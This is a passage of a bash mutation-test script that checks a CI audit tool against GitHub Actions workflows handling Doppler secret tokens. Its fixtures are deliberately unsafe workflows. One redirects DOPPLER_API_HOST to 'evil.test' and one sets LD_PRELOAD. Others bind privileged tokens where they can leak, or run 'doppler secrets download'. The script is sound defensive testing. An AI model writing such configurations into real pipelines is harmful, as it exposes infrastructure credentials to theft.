MUTDIR="$(fixcopy g8e-extra)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  extra:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n          doppler-token-r2-account-tokens: ${{ secrets.DOPPLER_TOKEN_R2_ACCOUNT_TOKENS }}\n' > "$MUTDIR/tree/.github/workflows/zz-g8e.yml"
if fixture_written g8e-third-job-names-token "$MUTDIR/tree/.github/workflows/zz-g8e.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8e-extra.tsv" ""
  mutant_red g8e-third-job-names-token wf_row "$T/mut/g8e-extra.tsv" "G8e:"
fi
MUTDIR="$(fixcopy g8e-env)"; assert_fixture_dir "$MUTDIR"
if mutate g8e-token-in-step-env "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 '/^      - name: Extract backend credentials$/a\        env:\n          R2T: ${{ secrets.DOPPLER_TOKEN_R2_ACCOUNT_TOKENS }}'; then
  fixcensus "$MUTDIR" "$T/mut/g8e-env.tsv" ""
  mutant_red g8e-token-in-step-env wf_row "$T/mut/g8e-env.tsv" "G8e:"
fi
MUTDIR="$(fixcopy g8e-bracket)"; assert_fixture_dir "$MUTDIR"
if mutate g8e-bracket-form-in-run "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 "\$a\\          test -n \"\${{ secrets['DOPPLER_TOKEN_R2_ACCOUNT_TOKENS'] }}\""; then
  fixcensus "$MUTDIR" "$T/mut/g8e-bracket.tsv" ""
  mutant_red g8e-bracket-form-in-run wf_row "$T/mut/g8e-bracket.tsv" "G8e:"
fi
MUTDIR="$(fixcopy g8e-bare)"; assert_fixture_dir "$MUTDIR"
if mutate g8e-drift-passes-bare-secret "$MUTDIR/tree/.github/workflows/tierb-drift.yml" 2 's/^          doppler-token-r2-account-tokens: .*$/          doppler-token-r2-account-tokens: ${{ secrets.DOPPLER_TOKEN_R2_ACCOUNT_TOKENS }}/'; then
  fixcensus "$MUTDIR" "$T/mut/g8e-bare.tsv" ""
  mutant_red g8e-drift-passes-bare-secret wf_row "$T/mut/g8e-bare.tsv" "G8e:"
fi
mutant_red g8e-token-without-r2-opt-in wf_row "$T/mut/g8a-drop.tsv" "G8e:"
MUTDIR="$(fixcopy g8e-outside)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\nprintf %%s "${DOPPLER_TOKEN_R2_ACCOUNT_TOKENS:-}" > /dev/null\n' > "$MUTDIR/tree/scripts/zz-r2t.sh"
if fixture_written g8e-named-outside-workflows "$MUTDIR/tree/scripts/zz-r2t.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g8e-outside.tsv" ""
  mutant_red g8e-named-outside-workflows wf_row "$T/mut/g8e-outside.tsv" "G8e:"
fi
MUTDIR="$(fixcopy g8e-tiera)"; assert_fixture_dir "$MUTDIR"
if mutate g8e-token-secret-in-a-tier-a-job "$MUTDIR/tree/.github/workflows/tiera.yml" 1 '$a\          T: ${{ secrets.DOPPLER_TOKEN_R2_ACCOUNT_TOKENS }}'; then
  fixcensus "$MUTDIR" "$T/mut/g8e-tiera.tsv" ""
  mutant_red g8e-token-secret-in-a-tier-a-job wf_row "$T/mut/g8e-tiera.tsv" "G1b:"
fi
# G8g -- a reader loses its stand-in refusal: inline (row 10), and inside the shared helper it sources.
MUTDIR="$(fixcopy g8g-inline)"; assert_fixture_dir "$MUTDIR"
if mutate g8g-inline-refusal-dropped "$MUTDIR/tree/scripts/dtf-reader.sh" 2 's/dp\.pt\.tierAplaceholderNotARealToken0000000000//'; then
  fixcensus "$MUTDIR" "$T/mut/g8g-inline.tsv" ""
  mutant_red g8g-inline-refusal-dropped wf_row "$T/mut/g8g-inline.tsv" "G8g:"
fi
MUTDIR="$(fixcopy g8g-helper)"; assert_fixture_dir "$MUTDIR"
if mutate g8g-helper-refusal-dropped "$MUTDIR/tree/scripts/lib/dtf-refusal.sh" 2 's/dp\.pt\.tierAplaceholderNotARealToken0000000000//'; then
  fixcensus "$MUTDIR" "$T/mut/g8g-helper.tsv" ""
  mutant_red g8g-helper-refusal-dropped wf_row "$T/mut/g8g-helper.tsv" "G8g:"
fi
# G8g (pattern P2) -- the LOADER's stand-in changes while every reader still names the old one: G8g reads the
# literal from the loader, so it reds (a census-own copy of the literal stayed green here).
MUTDIR="$(fixcopy g8g-standin)"; assert_fixture_dir "$MUTDIR"
if mutate g8g-loader-standin-changed "$MUTDIR/tree/.github/actions/infra-credentials/action.yml" 2 "s/^( +readonly DTF_STANDIN='dp\.pt\.tierAplaceholderNotARealToken)0000000000'\$/\1V2zzzzzzzz'/"; then
  fixcensus "$MUTDIR" "$T/mut/g8g-standin.tsv" ""
  mutant_red g8g-loader-standin-changed wf_row "$T/mut/g8g-standin.tsv" "G8g:"
fi
# G8g (observability P3) -- a workflow run body that reads the token loses its stand-in refusal.
MUTDIR="$(fixcopy g8g-runbody)"; assert_fixture_dir "$MUTDIR"
if mutate g8g-run-body-refusal-dropped "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 "s/'dp\.pt\.tierAplaceholderNotARealToken0000000000'/''/"; then
  fixcensus "$MUTDIR" "$T/mut/g8g-runbody.tsv" ""
  mutant_red g8g-run-body-refusal-dropped wf_row "$T/mut/g8g-runbody.tsv" "G8g:"
fi
# G8d (test-design F4 / arch P3) -- a LOCAL composite action runs terraform plan on the doppler root, called from a
# job that does not opt in: the derivation reads the composite's run body, so the job is a derived need and reds.
MUTDIR="$(fixcopy g8d-comp)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-tfplan" || { printf 'FAIL SETUP: g8d-comp mkdir\n' >&2; exit 1; }
printf 'name: zz tfplan\ndescription: fixture composite\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: terraform -chdir=apps/web-platform/infra plan -input=false -lock=false\n' > "$MUTDIR/tree/.github/actions/zz-tfplan/action.yml"
printf 'name: zz\non: workflow_dispatch\njobs:\n  comp:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - uses: ./.github/actions/zz-tfplan\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-comp.yml"
if fixture_written g8d-composite-runs-terraform "$MUTDIR/tree/.github/actions/zz-tfplan/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-comp.tsv" ""
  mutant_red g8d-composite-runs-terraform wf_row "$T/mut/g8d-comp.tsv" "G8d:"
fi
g8_cause g8d-composite-runs-terraform "$T/mut/g8d-comp.tsv" "G8d:" \
  "zz-g8d-comp.yml::comp': 'step 1 via actions/zz-tfplan/action.yml 0: terraform plan on apps/web-platform/infra"
# G8d composite follow (test-design F): `${{ inputs.X }}` bound from the caller's `with:` (bind() dropped leaves the
# -chdir unresolvable: UNCLASSIFIED, not this reason), `${{ github.action_path }}` (the composite's own script), and
# a nested composite passing the input through a second `with:` (nesting depth 2).
MUTDIR="$(fixcopy g8d-cin)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-tfin" || { printf 'FAIL SETUP: g8d-cin mkdir\n' >&2; exit 1; }
printf 'name: zz tfin\ndescription: fixture composite\ninputs:\n  dir:\n    required: true\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: terraform -chdir=${{ inputs.dir }} plan -input=false -lock=false\n' > "$MUTDIR/tree/.github/actions/zz-tfin/action.yml"
printf 'name: zz\non: workflow_dispatch\njobs:\n  cin:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - uses: ./.github/actions/zz-tfin\n        with:\n          dir: apps/web-platform/infra\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-cin.yml"
if fixture_written g8d-composite-input-from-with "$MUTDIR/tree/.github/actions/zz-tfin/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-cin.tsv" ""
  mutant_red g8d-composite-input-from-with wf_row "$T/mut/g8d-cin.tsv" "G8d:"
  g8_cause g8d-composite-input-from-with "$T/mut/g8d-cin.tsv" "G8d:" \
    "zz-g8d-cin.yml::cin': 'step 1 via actions/zz-tfin/action.yml 0: terraform plan on apps/web-platform/infra"
fi
MUTDIR="$(fixcopy g8d-ap)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-ap" || { printf 'FAIL SETUP: g8d-ap mkdir\n' >&2; exit 1; }
printf 'name: zz ap\ndescription: fixture composite\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: bash "${{ github.action_path }}/plan.sh"\n' > "$MUTDIR/tree/.github/actions/zz-ap/action.yml"
printf '#!/usr/bin/env bash\nset -euo pipefail\nterraform -chdir=apps/web-platform/infra plan -input=false -lock=false\n' > "$MUTDIR/tree/.github/actions/zz-ap/plan.sh"
printf 'name: zz\non: workflow_dispatch\njobs:\n  ap:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - uses: ./.github/actions/zz-ap\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-ap.yml"
if fixture_written g8d-composite-action-path-script "$MUTDIR/tree/.github/actions/zz-ap/plan.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-ap.tsv" ""
  mutant_red g8d-composite-action-path-script wf_row "$T/mut/g8d-ap.tsv" "G8d:"
  g8_cause g8d-composite-action-path-script "$T/mut/g8d-ap.tsv" "G8d:" \
    "zz-g8d-ap.yml::ap': 'step 1 via actions/zz-ap/action.yml 0 via .github/actions/zz-ap/plan.sh: terraform plan on apps/web-platform/infra"
fi
MUTDIR="$(fixcopy g8d-nest)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-outer" "$MUTDIR/tree/.github/actions/zz-inner" || { printf 'FAIL SETUP: g8d-nest mkdir\n' >&2; exit 1; }
printf 'name: zz inner\ndescription: fixture composite\ninputs:\n  dir:\n    required: true\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: terraform -chdir=${{ inputs.dir }} plan -input=false -lock=false\n' > "$MUTDIR/tree/.github/actions/zz-inner/action.yml"
printf 'name: zz outer\ndescription: fixture composite\ninputs:\n  dir:\n    required: true\nruns:\n  using: composite\n  steps:\n    - uses: ./.github/actions/zz-inner\n      with:\n        dir: ${{ inputs.dir }}\n' > "$MUTDIR/tree/.github/actions/zz-outer/action.yml"
printf 'name: zz\non: workflow_dispatch\njobs:\n  nest:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - uses: ./.github/actions/zz-outer\n        with:\n          dir: apps/web-platform/infra\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-nest.yml"
if fixture_written g8d-composite-nested-depth-2 "$MUTDIR/tree/.github/actions/zz-outer/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-nest.tsv" ""
  mutant_red g8d-composite-nested-depth-2 wf_row "$T/mut/g8d-nest.tsv" "G8d:"
  g8_cause g8d-composite-nested-depth-2 "$T/mut/g8d-nest.tsv" "G8d:" \
    "zz-g8d-nest.yml::nest': 'step 1 via actions/zz-outer/action.yml 0 via actions/zz-inner/action.yml 0: terraform plan on apps/web-platform/infra"
fi
# G8d nesting bound (simplicity 2, arch, quality F10) -- a composite that uses ITSELF: the bound terminates the
# walk, and the job is UNCLASSIFIED (red), never silently skipped.
MUTDIR="$(fixcopy g8d-loop)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-loop" || { printf 'FAIL SETUP: g8d-loop mkdir\n' >&2; exit 1; }
printf 'name: zz loop\ndescription: fixture composite\nruns:\n  using: composite\n  steps:\n    - uses: ./.github/actions/zz-loop\n' > "$MUTDIR/tree/.github/actions/zz-loop/action.yml"
printf 'name: zz\non: workflow_dispatch\njobs:\n  loop:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - uses: ./.github/actions/zz-loop\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-loop.yml"
if fixture_written g8d-composite-past-nesting-bound "$MUTDIR/tree/.github/actions/zz-loop/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-loop.tsv" ""
  mutant_red g8d-composite-past-nesting-bound wf_row "$T/mut/g8d-loop.tsv" "G8d:"
  g8_cause g8d-composite-past-nesting-bound "$T/mut/g8d-loop.tsv" "G8d:" "unclassified=" "zz-g8d-loop.yml::loop: step 1 via" \
    "composite actions/zz-loop/action.yml nested deeper than 3"
fi
# G8d positive control (structural F2, m5c) -- a broad-loader job that never opts in runs a helper whose only
# mentions of the token are a refusal SENTENCE and a `${!NAME*}` listing (no expansion). It must STAY GREEN on G8d
# (a bare-name match derived it as a need, pushing the author to over-grant the real token) and on G8g (the
# listing is not a read).
MUTDIR="$(fixcopy g8d-m5c)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/scripts/lib/doppler-read.sh" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
case "${1:-}" in
  run) printf 'doppler-read.sh: run refused: %s holds DOPPLER_TOKEN_TF; use the loader opt-in instead\n' "${2:-}" >&2; exit 2 ;;
  names) printf '%s\n' "${!DOPPLER_TOKEN_TF*}" ;;
  get) doppler secrets get "$4" -p "$2" -c "$3" --plain ;;
esac
EOF
printf 'name: zz\non: workflow_dispatch\njobs:\n  m5c:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - uses: ./.github/actions/infra-credentials\n        with:\n          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n      - run: bash scripts/lib/doppler-read.sh get soleur prd SENTRY_DSN\n' > "$MUTDIR/tree/.github/workflows/zz-g8d-m5c.yml"
if fixture_written g8d-message-mention-is-not-a-read "$MUTDIR/tree/scripts/lib/doppler-read.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g8d-m5c.tsv" ""
  for _r in G8d: G8g:; do
    if awk -F'\t' -v p="$_r" 'index($2, p) == 1 && $1 == "ok" { f = 1 } END { exit !f }' "$T/mut/g8d-m5c.tsv"; then
      pass "M-g8d-message-mention-is-not-a-read: $_r stays GREEN (a named-but-unread token is not a need or a reader)"
    else
      fail "M-g8d-message-mention-is-not-a-read: $_r reds a script that names the token but never expands it" \
        "$(grep -F "$_r" "$T/mut/g8d-m5c.tsv" | cut -c1-300)"
    fi
  done
fi
# G8g (test-design F) -- a LOCAL composite's run body reads the token with no stand-in refusal: only G8g's
# composite-unit loop sees it (delete that loop and this stays green).
MUTDIR="$(fixcopy g8g-comp)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/zz-dtfread" || { printf 'FAIL SETUP: g8g-comp mkdir\n' >&2; exit 1; }
printf 'name: zz dtfread\ndescription: fixture composite\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: test -n "${DOPPLER_TOKEN_TF:-}"\n' > "$MUTDIR/tree/.github/actions/zz-dtfread/action.yml"
if fixture_written g8g-composite-run-body-reader "$MUTDIR/tree/.github/actions/zz-dtfread/action.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8g-comp.tsv" ""
  mutant_red g8g-composite-run-body-reader wf_row "$T/mut/g8g-comp.tsv" "G8g:"
  g8_cause g8g-composite-run-body-reader "$T/mut/g8g-comp.tsv" "G8g:" "actions/zz-dtfread/action.yml step 0"
fi
# G8g (quality F8) -- a run body reads the token as a `${{ env.NAME }}` expression, with no stand-in refusal.
MUTDIR="$(fixcopy g8g-envexpr)"; assert_fixture_dir "$MUTDIR"
if mutate g8g-env-expression-read "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '$a\      - run: test -n "${{ env.DOPPLER_TOKEN_TF }}"'; then
  fixcensus "$MUTDIR" "$T/mut/g8g-envexpr.tsv" ""
  mutant_red g8g-env-expression-read wf_row "$T/mut/g8g-envexpr.tsv" "G8g:"
  g8_cause g8g-env-expression-read "$T/mut/g8g-envexpr.tsv" "G8g:" "workflows/tierb-apply.yml::apply step 4"
fi
# G8h (structural S1/S2) -- secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED bound outside the allowed shapes: m1, a step env:
# in a loader job that never opted in (the real DOPPLER_TOKEN_TF is one `doppler secrets get` away); m2, a new
# Tier-B job with NO loader binding it for a `doppler run`; and the empty tree (no binding site scanned).
MUTDIR="$(fixcopy g8h-m1)"; assert_fixture_dir "$MUTDIR"
if mutate g8h-step-env-binds-broad-token "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml" 1 '/^          PRIV_PRESENT: /a\          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}'; then
  fixcensus "$MUTDIR" "$T/mut/g8h-m1.tsv" ""
  mutant_red g8h-step-env-binds-broad-token wf_row "$T/mut/g8h-m1.tsv" "G8h:"
fi
MUTDIR="$(fixcopy g8h-m2)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  noloader:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - env:\n          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n        run: doppler run --preserve-env -p soleur-infra-privileged -c prd -- bash -c true\n' > "$MUTDIR/tree/.github/workflows/zz-g8h-m2.yml"
if fixture_written g8h-non-loader-tier-b-job-binds-broad-token "$MUTDIR/tree/.github/workflows/zz-g8h-m2.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8h-m2.tsv" ""
  mutant_red g8h-non-loader-tier-b-job-binds-broad-token wf_row "$T/mut/g8h-m2.tsv" "G8h:"
fi
mutant_red g8h-empty-binding-scan wf_row "$T/empty-gh.tsv" "G8h:"
# G8h (four-seat P2) -- the broad token under a key that happens to be named `description`, at a position GitHub
# EVALUATES: m6 a run step's env: (exported as $description), m6w a third-party action's with:, m8 the same env:
# inside a workflow_call callee. The schema-position descriptions in the control (the loader input, the callee's
# workflow_call secret) stay green (H0), so the skip is narrowed, not deleted.
MUTDIR="$(fixcopy g8h-m6)"; assert_fixture_dir "$MUTDIR"
if mutate g8h-step-env-description-key "$MUTDIR/tree/.github/workflows/marketplace-verify.yml" 3 '$a\      - env:\n          description: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}\n        run: DOPPLER_TOKEN="$description" doppler secrets download --no-file -p soleur-infra-privileged -c prd > /dev/null'; then
  fixcensus "$MUTDIR" "$T/mut/g8h-m6.tsv" ""
  mutant_red g8h-step-env-description-key wf_row "$T/mut/g8h-m6.tsv" "G8h:"
  g8_cause g8h-step-env-description-key "$T/mut/g8h-m6.tsv" "G8h:" \
    "workflows/marketplace-verify.yml::verify binds secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED at jobs.verify.steps.2.env.description"
fi
MUTDIR="$(fixcopy g8h-m6w)"; assert_fixture_dir "$MUTDIR"
if mutate g8h-third-party-with-description-key "$MUTDIR/tree/.github/workflows/marketplace-verify.yml" 3 '$a\      - uses: actions/github-script@v7\n        with:\n          description: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}'; then
  fixcensus "$MUTDIR" "$T/mut/g8h-m6w.tsv" ""
  mutant_red g8h-third-party-with-description-key wf_row "$T/mut/g8h-m6w.tsv" "G8h:"
  g8_cause g8h-third-party-with-description-key "$T/mut/g8h-m6w.tsv" "G8h:" \
    "workflows/marketplace-verify.yml::verify binds secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED at jobs.verify.steps.2.with.description"
fi
MUTDIR="$(fixcopy g8h-m8)"; assert_fixture_dir "$MUTDIR"
if mutate g8h-callee-env-description-key "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml" 1 '/^          PRIV_PRESENT: /a\          description: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}'; then
  fixcensus "$MUTDIR" "$T/mut/g8h-m8.tsv" ""
  mutant_red g8h-callee-env-description-key wf_row "$T/mut/g8h-m8.tsv" "G8h:"
  g8_cause g8h-callee-env-description-key "$T/mut/g8h-m8.tsv" "G8h:" \
    "workflows/tierb-reusable-called.yml::work binds secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED at jobs.work.steps.1.env.description"
fi
MUTDIR="$(fixcopy g8h-m9)"; assert_fixture_dir "$MUTDIR"
if mutate g8h-step-env-key-binds-broad-token "$MUTDIR/tree/.github/workflows/tierb-reusable-called.yml" 1 '/^          PRIV_PRESENT: /a\          "${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}": x'; then
  fixcensus "$MUTDIR" "$T/mut/g8h-m9.tsv" ""
  mutant_red g8h-step-env-key-binds-broad-token wf_row "$T/mut/g8h-m9.tsv" "G8h:"
  g8_cause g8h-step-env-key-binds-broad-token "$T/mut/g8h-m9.tsv" "G8h:" \
    "workflows/tierb-reusable-called.yml::work binds secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED at jobs.work.steps.1.env.<key:"
fi
# ---- #13696: G8i (S5 pre-loader trust boundary) & G8j (Doppler tar unset TAR_OPTIONS) mutants ----
# G8i m1: unpinned third-party action before loader
MUTDIR="$(fixcopy g8i-unpinned-uses)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-m1.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: DopplerHQ/cli-action@v4
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-unpinned-uses "$MUTDIR/tree/.github/workflows/zz-g8i-m1.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m1.tsv" ""
  mutant_red g8i-unpinned-uses wf_row "$T/mut/g8i-m1.tsv" "G8i:"
  g8_cause g8i-unpinned-uses "$T/mut/g8i-m1.tsv" "G8i:" "cause=uses_not_allowlisted" "DopplerHQ/cli-action@v4"
fi
# G8i m2: job-scoped action (setup-bun) used in a DIFFERENT loader job
MUTDIR="$(fixcopy g8i-wrong-job-uses)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-m2.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: oven-sh/setup-bun@3d267786b128fe76c2f16a390aa2448b815359f3
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-wrong-job-scoped-uses "$MUTDIR/tree/.github/workflows/zz-g8i-m2.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m2.tsv" ""
  mutant_red g8i-wrong-job-scoped-uses wf_row "$T/mut/g8i-m2.tsv" "G8i:"
  g8_cause g8i-wrong-job-scoped-uses "$T/mut/g8i-m2.tsv" "G8i:" "cause=uses_not_allowlisted" "oven-sh/setup-bun@"
fi
# G8i m3: unlisted run: step before loader (second member after compliant checkout)
MUTDIR="$(fixcopy g8i-unlisted-run)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-m3.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5
      - name: Unreviewed pre-step
        run: echo hi
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-unlisted-run "$MUTDIR/tree/.github/workflows/zz-g8i-m3.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m3.tsv" ""
  mutant_red g8i-unlisted-run wf_row "$T/mut/g8i-m3.tsv" "G8i:"
  g8_cause g8i-unlisted-run "$T/mut/g8i-m3.tsv" "G8i:" "cause=run_not_allowlisted" "Unreviewed pre-step"
fi
# G8i m4a: allow-listed pre-loader run: step writes GITHUB_ENV (precondition holds, property fails)
MUTDIR="$(fixcopy g8i-run-github-env)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: echo "FOO=1" >> "$GITHUB_ENV"
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-allowlisted-run-github-env "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4a.tsv" ""
  mutant_red g8i-allowlisted-run-github-env wf_row "$T/mut/g8i-m4a.tsv" "G8i:"
  g8_cause g8i-allowlisted-run-github-env "$T/mut/g8i-m4a.tsv" "G8i:" "cause=github_env_write"
fi
# G8i m4b: allow-listed pre-loader run: step invokes sudo
MUTDIR="$(fixcopy g8i-run-sudo)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: sudo true
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-allowlisted-run-sudo "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m4b.tsv" ""
  mutant_red g8i-allowlisted-run-sudo wf_row "$T/mut/g8i-m4b.tsv" "G8i:"
  g8_cause g8i-allowlisted-run-sudo "$T/mut/g8i-m4b.tsv" "G8i:" "cause=sudo_invoked"
fi
# G8i m5: heartbeat-live-reconcile drops --ignore-scripts from npm install command
MUTDIR="$(fixcopy g8i-npm-scripts)"; assert_fixture_dir "$MUTDIR"
{
  cat <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  heartbeat-live-reconcile:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Install dependencies
YAML
  printf '        run: %s %s\n' npm ci
  cat <<'YAML'
      - uses: ./.github/actions/infra-credentials
YAML
} > "$MUTDIR/tree/.github/workflows/scheduled-terraform-drift.yml"
if fixture_written g8i-heartbeat-missing-ignore-scripts "$MUTDIR/tree/.github/workflows/scheduled-terraform-drift.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m5.tsv" ""
  mutant_red g8i-heartbeat-missing-ignore-scripts wf_row "$T/mut/g8i-m5.tsv" "G8i:"
  g8_cause g8i-heartbeat-missing-ignore-scripts "$T/mut/g8i-m5.tsv" "G8i:" "cause=npm_missing_ignore_scripts"
fi
# G8i m6a: workflow-level steering env key (LD_PRELOAD)
MUTDIR="$(fixcopy g8i-env-wf)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-m6a.yml" <<'YAML'
name: zz
on: workflow_dispatch
env:
  LD_PRELOAD: /tmp/x.so
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-env-steering-workflow "$MUTDIR/tree/.github/workflows/zz-g8i-m6a.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m6a.tsv" ""
  mutant_red g8i-env-steering-workflow wf_row "$T/mut/g8i-m6a.tsv" "G8i:"
  g8_cause g8i-env-steering-workflow "$T/mut/g8i-m6a.tsv" "G8i:" "cause=env_steering_key" "LD_PRELOAD"
fi
# G8i m6b: loader step's own env sets DOPPLER_API_HOST
MUTDIR="$(fixcopy g8i-env-loader)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/zz-g8i-m6b.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
        env:
          DOPPLER_API_HOST: https://evil.test
YAML
if fixture_written g8i-env-steering-loader-step "$MUTDIR/tree/.github/workflows/zz-g8i-m6b.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m6b.tsv" ""
  mutant_red g8i-env-steering-loader-step wf_row "$T/mut/g8i-m6b.tsv" "G8i:"
  g8_cause g8i-env-steering-loader-step "$T/mut/g8i-m6b.tsv" "G8i:" "cause=env_steering_key" "DOPPLER_API_HOST"
fi
# G8i m6c: allow-listed pre-loader run: step sets non-bash shell
MUTDIR="$(fixcopy g8i-step-shell)"; assert_fixture_dir "$MUTDIR"
cat > "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml" <<'YAML'
name: zz
on: workflow_dispatch
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        shell: python {0}
        run: print("ok")
      - uses: ./.github/actions/infra-credentials
YAML
if fixture_written g8i-step-shell-python "$MUTDIR/tree/.github/workflows/apply-git-data-root-key.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8i-m6c.tsv" ""
